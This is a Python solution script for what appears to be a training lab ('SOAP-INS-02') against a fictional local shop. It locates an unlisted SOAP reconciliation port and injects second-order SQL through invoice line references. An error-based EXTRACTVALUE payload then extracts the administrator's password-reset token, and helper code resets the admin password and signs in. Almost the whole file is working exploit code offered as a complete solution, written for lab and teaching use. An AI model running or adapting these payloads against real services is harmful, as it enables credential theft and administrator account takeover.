#!/usr/bin/env python3
"""SOAP-INS-02: Invoice reconciliation port. Complete solution script.

Reads the administrator's reset token through InvoiceService. The WSDL's service has a second port,
/soap/InvoiceService/reconcile, with ReconcileInvoice; SubmitInvoice stores line references safely and
reconciliation concatenates them, with MySQL's message in the fault.

Usage: python3 solve.py --shop http://127.0.0.1:8380 --cookie '<nexamart_session of the launched tab>'

Standard library only, no internet needed; runs in under a minute.
"""
import argparse
import http.cookies
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LEARNER = ("casey.morgan", "NexaShop!24")
NEW_PASSWORD = "Takeover-Pass-2024!"
TOKEN_ALPHABET = "0123456789abcdefghijklmnopqrstuvwxyz"  # reset tokens: 20 lowercase letters and digits


class Failed(Exception):
    """A step did not answer as the vulnerable build does (for example on the patched build)."""


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Shop:
    """A small HTTP client for the shop: keeps its cookies and does not follow redirects."""

    def __init__(self, base: str, cookie: str):
        self.base = base.rstrip("/")
        self.cookies = {"nexamart_session": cookie}
        self.opener = urllib.request.build_opener(_NoRedirect)

    def request(self, method, path, body=None, headers=None):
        headers = dict(headers or {})
        headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in self.cookies.items())
        if isinstance(body, str):
            body = body.encode("utf-8")
        req = urllib.request.Request(self.base + path, data=body, headers=headers, method=method)
        try:
            with self.opener.open(req, timeout=60) as r:
                status, hdrs, data = r.status, r.headers, r.read()
        except urllib.error.HTTPError as e:
            status, hdrs, data = e.code, e.headers, e.read()
        for raw in hdrs.get_all("Set-Cookie") or []:
            jar = http.cookies.SimpleCookie()
            jar.load(raw)
            self.cookies.update({name: morsel.value for name, morsel in jar.items()})
        return status, {k.lower(): v for k, v in hdrs.items()}, data.decode("utf-8", "replace")


def call(shop, method, path, key=None, body=None, headers=None):
    """One API request; JSON bodies are encoded here. Returns (status, headers, parsed JSON or None, text)."""
    headers = dict(headers or {})
    if key:
        headers["Authorization"] = f"Bearer {key}"
    if body is not None and not isinstance(body, (str, bytes)):
        body = json.dumps(body)
        headers.setdefault("Content-Type", "application/json")
    status, hdrs, text = shop.request(method, path, body, headers)
    try:
        data = json.loads(text)
    except ValueError:
        data = None
    return status, hdrs, data, text


def post_form(shop, path, fields, page=None):
    status, _, html = shop.request("GET", page or path)
    m = re.search(r'name="csrf_token" value="([^"]+)"', html)
    if not m:
        raise Failed(f"no form on {page or path} (HTTP {status})")
    body = urllib.parse.urlencode(dict(fields, csrf_token=m.group(1)))
    return shop.request("POST", path, body, {"Content-Type": "application/x-www-form-urlencoded"})


def sign_in(shop, username, password):
    status, headers, _ = post_form(shop, "/account/login", {"username": username, "password": password})
    if status != 302:
        raise Failed(f"could not sign in as {username}")
    return headers.get("location", "")


def api_key(shop):
    """The signed-in account's API key, from the account page."""
    _, _, html = shop.request("GET", "/account")
    m = re.search(r'value="(nxk_[0-9]+_[0-9a-f]{24})"', html)
    if not m:
        raise Failed("no API key on the account page")
    return m.group(1)


def bisect(oracle, alphabet=TOKEN_ALPHABET, length=20):
    """Read a secret one character at a time; oracle(position, code) answers: is that character's code > code?"""
    out = ""
    for pos in range(1, length + 1):
        lo, hi = 0, len(alphabet) - 1
        while lo < hi:
            mid = (lo + hi) // 2
            if oracle(pos, ord(alphabet[mid])):
                lo = mid + 1
            else:
                hi = mid
        out += alphabet[lo]
        print(f"  {pos:2d}/{length} {out}", file=sys.stderr)
    return out


def take_over(shop, token):
    """Use the reset token, choose a new password and sign in as administrator."""
    page = f"/account/reset-password?token={token}"
    if 'name="confirm"' not in shop.request("GET", page)[2]:
        raise Failed(f"the reset page rejected the token {token!r}")
    status, _, _ = post_form(shop, "/account/reset-password",
                             {"token": token, "password": NEW_PASSWORD, "confirm": NEW_PASSWORD}, page=page)
    if status != 302:
        raise Failed("the new password was not accepted")
    if "/admin" not in sign_in(shop, "administrator", NEW_PASSWORD):
        raise Failed("signed in, but not to the back office")


def main(solve):
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--shop", default="http://127.0.0.1:8380", help="the shop's URL (default: %(default)s)")
    parser.add_argument("--cookie", required=True, help="the nexamart_session cookie of the tab the lab opened")
    parser.add_argument("--collab", default="", help="your collaborator domain, from the lab page (out-of-band labs)")
    args = parser.parse_args()
    started = time.monotonic()
    try:
        result = solve(Shop(args.shop, args.cookie), args)
    except Failed as exc:
        sys.exit(f"Failed: {exc}")
    print(f"Done in {time.monotonic() - started:.0f} s: {result}")


import base64
import html as _html
import os
import uuid
import xml.etree.ElementTree as ET
from xml.sax.saxutils import escape

SOAPENV = "http://schemas.xmlsoap.org/soap/envelope/"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"


def sandbox_account(shop):
    """The sandbox supplier account, from the shop's Suppliers page."""
    page = shop.request("GET", "/suppliers")[2]
    m = re.search(r'<td>Username</td><td class="mono">([^<]+)</td>.*?<td>Password</td><td class="mono">([^<]+)</td>',
                  page, re.S)
    if not m:
        raise Failed("no sandbox account on the Suppliers page")
    return _html.unescape(m.group(1)), _html.unescape(m.group(2))


def security(account):
    """A WS-Security UsernameToken with a fresh nonce (each nonce may be used once)."""
    nonce = base64.b64encode(os.urandom(16)).decode()
    return (f'<wsse:Security xmlns:wsse="{WSSE}"><wsse:UsernameToken><wsse:Username>{escape(account[0])}'
            f'</wsse:Username><wsse:Password>{escape(account[1])}</wsse:Password><wsse:Nonce>{nonce}</wsse:Nonce>'
            '</wsse:UsernameToken></wsse:Security>')


def soap(shop, path, action, body, header="", encoding="utf-8"):
    """POST one SOAP 1.1 envelope. Returns (HTTP status, response text)."""
    envelope = (f'<?xml version="1.0" encoding="{encoding.upper()}"?>\n<soap:Envelope xmlns:soap="{SOAPENV}">'
                f"<soap:Header>{header}</soap:Header><soap:Body>{body}</soap:Body></soap:Envelope>")
    status, _, text = shop.request("POST", path, envelope.encode(encoding),
                                   {"Content-Type": f"text/xml; charset={encoding}", "SOAPAction": f'"{action}"'})
    return status, text


def values(text, name):
    """The text of every element with this local name in a SOAP message."""
    try:
        root = ET.fromstring(text.encode("utf-8"))
    except ET.ParseError:
        return []
    return [el.text or "" for el in root.iter() if el.tag.rsplit("}", 1)[-1] == name]


def fault(text):
    """(faultstring, detail) of a SOAP fault, or None."""
    found = values(text, "faultstring")
    return (found[0], " ".join(values(text, "message"))) if found else None


IV = "urn:nexamart:supplier:invoices:2025"


def solve(shop, args):
    account = sandbox_account(shop)
    # 1. The WSDL's service has two ports; the second one is not on the service page.
    wsdl = shop.request("GET", "/soap/InvoiceService?wsdl")[2]
    m = re.search(r'<wsdl:port name="InvoiceReconcileSoap"[^>]*><soap:address location="[^"]*(/soap/[^"]+)"', wsdl)
    if not m:
        raise Failed("no reconciliation port in the WSDL")
    reconcile_path = m.group(1)

    def submit(reference):
        body = (f'<iv:SubmitInvoice xmlns:iv="{IV}"><iv:poNumber>PO-1002</iv:poNumber><iv:line><iv:reference>'
                f"{escape(reference)}</iv:reference><iv:amount>12.50</iv:amount></iv:line></iv:SubmitInvoice>")
        text = soap(shop, "/soap/InvoiceService", f"{IV}#SubmitInvoice", body, security(account))[1]
        number = values(text, "invoiceNumber")
        if not number:
            raise Failed(f"no invoice number: {fault(text)}")
        return number[0]

    def reconcile(number):
        body = f'<iv:ReconcileInvoice xmlns:iv="{IV}"><iv:invoiceNumber>{number}</iv:invoiceNumber></iv:ReconcileInvoice>'
        return soap(shop, reconcile_path, f"{IV}#ReconcileInvoice", body, security(account))[1]

    print(values(reconcile(submit("AUD-10013")), "matched"), file=sys.stderr)
    # 2. Stored safely, concatenated on reconciliation (second order); the fault shows MySQL's message.
    found = fault(reconcile(submit("AUD-10013'")))
    if not found or "SQL syntax" not in found[1]:
        raise Failed(f"the reference is not concatenated: {found}")
    # 3. Error-based: EXTRACTVALUE() puts the token into the message.
    found = fault(reconcile(submit("x' OR EXTRACTVALUE(1,CONCAT(0x7e,(SELECT token FROM password_resets "
                                   "WHERE user_id=1)))-- -")))
    m = re.search(r"'~([0-9a-z]{20})'", (found or ("", ""))[1])
    if not m:
        raise Failed(f"no token in the fault: {found}")
    return f"reset token {m.group(1)}"


if __name__ == "__main__":
    main(solve)
